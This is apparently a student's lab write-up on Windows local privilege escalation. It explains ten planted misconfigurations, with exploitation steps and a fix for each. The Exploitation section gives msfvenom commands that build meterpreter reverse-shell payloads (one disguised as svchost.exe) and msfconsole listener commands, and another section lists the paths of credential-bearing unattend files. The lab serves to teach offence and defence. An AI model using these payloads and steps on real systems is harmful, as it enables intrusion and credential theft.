# Windows Local Privilege Escalation

## Task 1: WinPEAS Enumeration

<img width="1090" height="601" alt="image" src="https://github.com/user-attachments/assets/dcd7587e-1996-404e-827a-7d970ae8da75" />
WinPEAS banner<br>

</br>
<br>
**Questions to Answer:**

**What hash algorithm does WinPEAS use for verification? What is the file hash?**
<img width="584" height="104" alt="image" src="https://github.com/user-attachments/assets/a874c2ac-3289-4e8a-ab9d-becc882c33d1" />

**What does the RED/YELLOW/GREEN color coding indicate?**

Red indicates special privilege over an object or misconfiguration, yellow indicates links, and green indicates protection or that something is well configured.

**How long did the full scan take? What factors affect scan duration?**

The full scan could not finish, as the Windows VM froze when running it. I would imagine the main factor that affects the duration is the system specs.



## Task 2: Setup Vulnerable VM

To allow the setup script to be run, the execution policy can be set with `Set-ExecutionPolicy Bypass -Scope Process -Force`

The 10 vulnerabilities are listed below:  
<img width="362" height="201" alt="image" src="https://github.com/user-attachments/assets/99fd0dca-984f-446e-95cf-849be555a97e" />

**1. Unquoted Service Path**
   > An unquoted service path is a service that has a path with unquoted spaces in it, like `C:\Program Files\Vulnerable Service\Vulnerable Service.exe`. Windows will try to find the correct filepath in sequence, starting with `C:\Program.exe`, then `C:\Program Files\Vulnerable.exe`, etc. A malicious service can be placed somewhere that it will be run like this, and as long as the service runs with SYSTEM privileges, the malicious service will run as SYSTEM.

More info on this vulnerability can be found [here](https://medium.com/@SumitVerma101/windows-privilege-escalation-part-1-unquoted-service-path-c7a011a8d8ae).

To exploit an unquoted service path (`C:\Program Files\Vulnerable Service\Vulnerable Service.exe` for example), simply place a malicious service in `C:\Program Files\Vulnerable Service\Vulnerable.exe`, and it will be run with SYSTEM privileges.

To fix this vulnerability, place quotes around folders or files with spaces in the paths to service executables. It would also be a good idea to limit who can place files in places services might be located.

**2. AlwaysInstallElevated**
   > AlwaysInstallElevated is a windows policy that grants elevated privileges to applications during installation. A malicious program could exploit this vulnerability by including malicious code in the installer, which will be run with SYSTEM privileges when the installer is run.

More info on this vulnerability can be found [here](https://medium.com/@persecure/windows-privilege-escalation-alwaysinstallelevated-8e83f7d1bbc6).

To exploit this vulnerability, create a malicious msi file (this can be done with msfvenom), transfer it to the target machine, set up a listener, and run the payload on the target machine.

To fix this vulnerability, ensure that AlwaysInstallElevated is disabled in the registry.


**3. Weak Service Permissions**
   > This vulnerability is a misconfiguration in which a service's configuration can be modified by any user. This could allow a user to modify the service to execute a malicious file, rather than the legitimate service binary.

More info on this vulnerability can be found [here](https://www.ired.team/offensive-security/privilege-escalation/weak-service-permissions).

To exploit this vulnerability, create a malicious payload, place it on the target machine, start a listener on the C2 machine, point the service to execute the payload, and start the service.

To fix this vulnerability, modify the service permissions to ensure that only authorized users have SERVICE_CHANGE_CONFIG or SERVICE_ALL_ACCESS permissions.


**4. Service with Weak Registry Permissions**
   > This vulnerability is a misconfiguration in which any user can modify the ImagePath key in the registry entry for the vulnerable service.

More info on this vulnerability can be found [here](https://medium.com/r3d-buck3t/abuse-service-registry-acls-windows-privesc-f88079140509).

To exploit this vulnerability, create a malicious payload, place it on the target machine, modify the ImagePath key to point to the payload, and restart the service.

To fix this vulnerability, modify the service permissions to ensure that only authorized users can modify the registry keys for services.


**5. DLL Hijacking**
   > This vulnerability arises when a service or application tries to load a DLL that it doesn't know the full path to. If a malicious DLL is placed in a location where it will be found before the legitimate DLL, it will use the malicious DLL instead of the legitimate one. If the service or application is running with SYSTEM privileges, then the payload will be run with SYSTEM privileges as well.

More info on this vulnerability can be found [here](https://conscia.com/blog/gaining-system-privileges-via-dll-hijacking/).

To exploit this vulnerability, create a malicious DLL payload, place it on the target machine in a location where it will be found and executed before the legitimate DLL.

To fix this vulnerability, ensure that vulnerable folders allow only the necessary users to write to them.


**6. Missing Service Binary**
   > This vulnerability arises when a service points to a non-existent binary. If a non-privileged user can write to the directory the binary should be in, they can simply place a malicious binary in the location the service points to. If the service runs as SYSTEM, so will the malicious payload.

More info on this vulnerability can be found [here](https://www.thehacker.recipes/infra/privilege-escalation/windows/weak-service-permissions).

To exploit this vulnerability, create a malicious payload and place it in the location pointed to by the service. When the service runs, the payload will be executed.

To fix this vulnerability, ensure that unauthorized users cannot write to directories like these.


**7. Writable PATH Directory**
   > This vulnerability arises when the system PATH includes a directory that can be written to by any user. If a service attempts to load a DLL or file without specifying the file path, the system will search for the file, and eventually find the malicious payload disguised as the legitimate file. If the service runs with SYSTEM privileges, so will the malicious payload.

More info on this vulnerability can be found [here](https://www.praetorian.com/blog/red-team-local-privilege-escalation-writable-system-path-privilege-escalation-part-1/).

To exploit this vulnerability, create a malicious payload and place it in the writable system PATH directory. Run a service that will find the payload and execute it.

To fix this vulnerability, ensure that all PATH directories are only writable by authorized users.


**8. Insecure Startup Folder Permissions**
   > This vulnerability arises when any user can write to the all users startup folder. A malicious executable could be placed in this folder, and it would be run at login for all users. Since it will be run at the privilege level of whichever user logs in, it will run with escalated privileges if a privileged user logs in.

More info on this vulnerability can be found [here](https://medium.com/@arrahim30/windows-privilege-escalation-startup-folder-1e9cfcefe0ec).

To exploit this vulnerability, create a malicious payload and place it in startup folder. When a user logs in, the payload will be activated.

To fix this vulnerability, ensure that unauthorized users cannot write to the startup folder directory.


**9. Unattend file with credentials**
   > Unattend files are XML files that are used to automate the Windows installation process. These files often include plaintext credentials. If they contain privileged credentials and can be read by unauthorized users, they can be stolen and used to elevate to a higher privilege account.

More info on this vulnerability can be found [here](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/AnswerFiles.md).

To exploit this vulnerability, simply search for unattend files with plaintext credentials. They can often be found in the following locations: 
* `C:\Windows\Panther\unattend.xml`
* `C:\Windows\Panther\Unattend\unattend.xml`
* `C:\Windows\System32\Sysprep\unattend.xml`
* `C:\Windows\System32\Sysprep\sysprep.xml`
* `C:\Windows\System32\Sysprep\Panther\unattend.xml`
* `C:\Windows\sysprep.inf`
* `C:\Windows\unattend.xml`
* `C:\unattend.xml`
* `C:\sysprep.inf`

To fix this vulnerability, ensure that credentials are not stored in files accessible by unauthorized users.


**10. Scheduled Task with Unquoted Path**
   > This vulnerability is basically the same as the unquoted service path vulnerability. A scheduled task with an unquoted path is vulnerable to having a malicious binary placed in the path, where it will be executed instead of the legitimate task. If the task runs with SYSTEM privileges, so will the malicious binary.

More info on this vulnerability can be found [here](https://medium.com/@SumitVerma101/windows-privilege-escalation-part-1-unquoted-service-path-c7a011a8d8ae).

To exploit this vulnerability, place a malicious binary in the path that will be checked due to the unquoted path. It will be executed instead of the legitimate binary, with the privileges of the scheduled task.

To fix this vulnerability, ensure that file paths are quoted correctly.


## Task 3:  Re-run WinPEAS  

Unfortunately, WinPEAS will not run without freezing, so this part of the lab cannot be completed.

## Task 4: Exploitation

### msfvenom exe RAT payload
`msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe > svchost.exe`
| Payload | LHOST | LPORT |
| -------- | -------- | -------- |
| windows/meterpreter/reverse_tcp | 10.0.17.24 | 8000 |


### msfvenom malicious service RAT payload
`msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe-service > missing.exe`
| Payload | LHOST | LPORT |
| -------- | -------- | -------- |
| windows/meterpreter/reverse_tcp | 10.0.17.24 | 8000 |


### Metasploit Listener

To set up a listener with msfconsole, use the following commands:  
`msfconsole -q`  
`use payload windows/meterpreter/reverse_tcp`  
`show options`  
`set LHOST <KALI IP>`  
`set LPORT 8000`  
`exploit -j`

## [Exploitation Video](https://drive.google.com/file/d/1AqCdI8Sn9dXxs_yHpu5_ljxuq6-uBlo9/view?usp=sharing)


## Reflection Questions

1. What did you like the most about this assignment?  

I really enjoyed learning about all the different types of escalation, and then getting to choose which ones to do, as well as the fact that nothing was just spelled out in the lab doc, I had to actually research on my own.

2. What did you like the least about this assignment?
  
The system resources on the VMs for this class are extremely low, which made working on the Windows computer extremely slow and tedious. (And WinPEAS didn't work).